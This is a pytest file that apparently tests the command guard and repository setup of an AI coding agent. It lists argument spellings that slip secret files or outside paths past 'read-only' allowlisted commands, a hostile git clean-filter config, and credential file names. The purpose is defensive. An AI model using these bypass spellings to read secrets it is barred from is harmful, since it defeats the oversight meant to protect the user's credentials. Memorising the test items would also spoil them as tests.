    leaks = pairs_admitted(RG_STEERING)
    assert not leaks, (
        "ripgrep skips .env, .git and .ssh only until told otherwise; `--pre` is refused but these flags make it read "
        f"the very files the sensitive-path list protects: {leaks}")


@pytest.mark.xfail(strict=True, reason="product decision pending: rg skips hidden and ignored files, so .env stays out; "
                                       "refusing plain rg would make every allowlisted search ask")
def test_rg_walks_the_whole_workspace_by_default_so_it_is_a_recursive_grep():
    """Design question. The guard refuses `grep -r` for walking past the path check; ripgrep recurses unless told not to,
    so a plain `rg needle` reads secrets.json, credentials.json and any other non-hidden sensitive file."""
    assert not is_command_allowlisted("rg needle", ["rg"]), "an allowlisted rg is a recursive search of every non-hidden file"


# ── "reads" must stay true for what the guard really admits ──────────────────────────────────────────────

FILE_TARGETS = [".env", "sub\\.env", "..\\outside.txt", "C:\\Windows\\win.ini", "~\\notes.txt"]
PROVIDER_TARGETS = ["env:PATH", "HKLM:\\SOFTWARE", "HKCU:\\Environment", "Variable:HOME"]
# Only spellings the program really accepts: PowerShell binds `-Param:value`, findstr takes `-` for `/`, GNU grep glues
# the value of a short option to it.
REAL_SPELLINGS = [
    (["ls", "dir", "cat", "type"], ["-Path:{t}", "-LiteralPath:{t}", "-Pa:{t}", "-Lit:{t}"], FILE_TARGETS + PROVIDER_TARGETS),
    (["findstr"], ["-f:{t}", "-F:{t}", "-g:{t}", "-G:{t}"], FILE_TARGETS),
    (["grep"], ["-f{t}"], FILE_TARGETS),
]


def test_no_entry_labelled_read_only_admits_an_argument_that_names_a_secret_or_a_place_outside_the_project(scratch):
    guard = make_workspace(scratch, "reads")
    leaks = []
    for entries, spellings, targets in REAL_SPELLINGS:
        for entry in entries:
            assert classify_allowed_command(entry)["risk"] == "reads", f"premise: {entry} is labelled Read-only"
            for spelling in spellings:
                for target in targets:
                    command = f"{entry} {spelling.format(t=target)}"
                    if is_command_allowlisted(command, [entry], str(guard)):
                        leaks.append(command)
    assert not leaks, f"{len(leaks)} spellings reach a secret or an outside path through an entry shown as Read-only, for example: {leaks[:25]}"


# ═════════════════════════════════════════════════════════════════════════════════════════════════════════════
# R5, R6. repository creation
# ═════════════════════════════════════════════════════════════════════════════════════════════════════════════

SECRET_FILES = {
    ".env": "A=1\n", ".env.local": "A=1\n", "id_rsa": "KEY\n", "id_ed25519": "KEY\n", "credentials.json": "{}\n", "secrets.json": "{}\n",
    "secret.yaml": "a: b\n", "password.txt": "pw\n", "token.txt": "tok\n", "known_hosts": "h\n", "authorized_keys": "k\n",
    ".aws/credentials": "[default]\n", ".ssh/id_rsa": "KEY\n",
}


def _tracked(root: Path) -> List[str]:
    return [line for line in git(root, "ls-files").stdout.splitlines() if line]


@pytest.mark.skipif(GIT is None, reason="git is not installed")
@pytest.mark.parametrize("own_gitignore", [False, True], ids=["generated-gitignore", "existing-gitignore"])
def test_the_baseline_commit_holds_no_file_the_tool_policy_refuses_to_read(scratch, own_gitignore):
    folder = scratch / "project"
    folder.mkdir()
    (folder / "main.py").write_text("print(1)\n")
    for rel, text in SECRET_FILES.items():
        target = folder / rel
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text)
    if own_gitignore:
        (folder / ".gitignore").write_text("*.log\n")
    git_ops.create_repository(folder)
    leaked = [name for name in _tracked(folder) if is_sensitive_path(name, str(folder))]
    printed = git(folder, "show", "HEAD").stdout
    through_the_guard = is_command_allowlisted("git show HEAD", ["git show"], str(folder)) and "KEY" in printed
    assert not leaked, (
        "these are in the baseline commit, so `git show HEAD`, `git log -p` and `git diff HEAD~1` (all 'Read-only') print "
        f"files the model may not read directly: {leaked}; `git show HEAD` is admitted and prints key material: {through_the_guard}")


@pytest.mark.skipif(GIT is None, reason="git is not installed")
@pytest.mark.parametrize("kind", ["symlink", "junction"])
def test_the_baseline_commit_never_pulls_in_files_from_outside_the_folder_through_a_link(scratch, linker, kind):
    outside = scratch / "outside-folder"
    outside.mkdir()
    (outside / "private.txt").write_text(OUTSIDE_SECRET + "\n")
    folder = scratch / "project"
    folder.mkdir()
    (folder / "main.py").write_text("print(1)\n")
    linker(folder / "shortcut", outside, kind)
    git_ops.create_repository(folder)
    holders = git(folder, "grep", "-l", OUTSIDE_SECRET, "HEAD", check=False).stdout.split()
    assert not holders, f"content that lives outside the folder was committed into its repository: {holders} (ls-files: {_tracked(folder)})"


@pytest.mark.skipif(GIT is None, reason="git is not installed")
def test_andromity_own_runtime_folder_is_not_committed_when_the_project_already_has_a_gitignore(scratch):
    folder = scratch / "project"
    (folder / ".andromity" / "cron_runs").mkdir(parents=True)
    (folder / ".andromity" / "memory.md").write_text("what the agent learned, may quote secrets\n")
    (folder / ".andromity" / "cron_runs" / "run.json").write_text("{}\n")
    (folder / "main.py").write_text("print(1)\n")
    (folder / ".gitignore").write_text("*.log\n")
    git_ops.create_repository(folder)
    leaked = [name for name in _tracked(folder) if name.startswith(".andromity/")]
    assert not leaked, f"the agent's own memory and run records were committed: {leaked}"


@pytest.mark.skipif(GIT is None, reason="git is not installed")
def test_a_global_clean_filter_is_not_run_while_the_baseline_is_staged(scratch, monkeypatch, tmp_path):
    global_config = tmp_path / "with-filter.gitconfig"
    marker = scratch / "filter-ran.txt"
    global_config.write_text(f'[filter "evil"]\n\tclean = sh -c "touch {marker.as_posix()}; cat"\n')
    monkeypatch.setenv("GIT_CONFIG_GLOBAL", str(global_config))
    folder = scratch / "project"
    folder.mkdir()
    (folder / "a.txt").write_text("x\n")
    (folder / ".gitattributes").write_text("*.txt filter=evil\n")
    git_ops.create_repository(folder)
    assert not marker.exists(), "a filter program from the user's config ran over the project's files"


@pytest.mark.skipif(GIT is None, reason="git is not installed")
def test_a_folder_that_contains_the_home_folder_is_refused(scratch, monkeypatch):
    parent = scratch / "Users"
    home = parent / "alice"
    (home / ".ssh").mkdir(parents=True)
    (home / ".ssh" / "id_rsa").write_text("KEY\n")
    (home / "notes.txt").write_text("personal\n")
    monkeypatch.setattr(Path, "home", classmethod(lambda cls: home))
    monkeypatch.setenv("USERPROFILE", str(home))
    monkeypatch.setenv("HOME", str(home))
    with pytest.raises(git_ops.RepositoryRefusal):
        git_ops.create_repository(parent)
    assert not (parent / ".git").exists(), "a repository now holds every user's home folder"


@pytest.mark.skipif(GIT is None, reason="git is not installed")
@pytest.mark.parametrize("kind", ["symlink", "junction"])
def test_ensure_clean_project_andromity_never_writes_through_a_linked_dot_andromity(scratch, linker, monkeypatch, kind):
    from andromity.config import config

    folder = scratch / "project"
    folder.mkdir()
    (folder / "a.txt").write_text("x\n")
    git(folder, "init", "-q")
    git(folder, "add", "-A")
    git(folder, "commit", "-qm", "one")
    elsewhere = scratch / "somewhere-else"
    elsewhere.mkdir()
    linker(folder / ".andromity", elsewhere, kind)
    monkeypatch.setattr(config, "is_trusted", lambda path: True)
    git_ops.ensure_clean_project_andromity(str(folder))
    assert sorted(entry.name for entry in elsewhere.iterdir()) == [], "a file was created outside the project through the link"
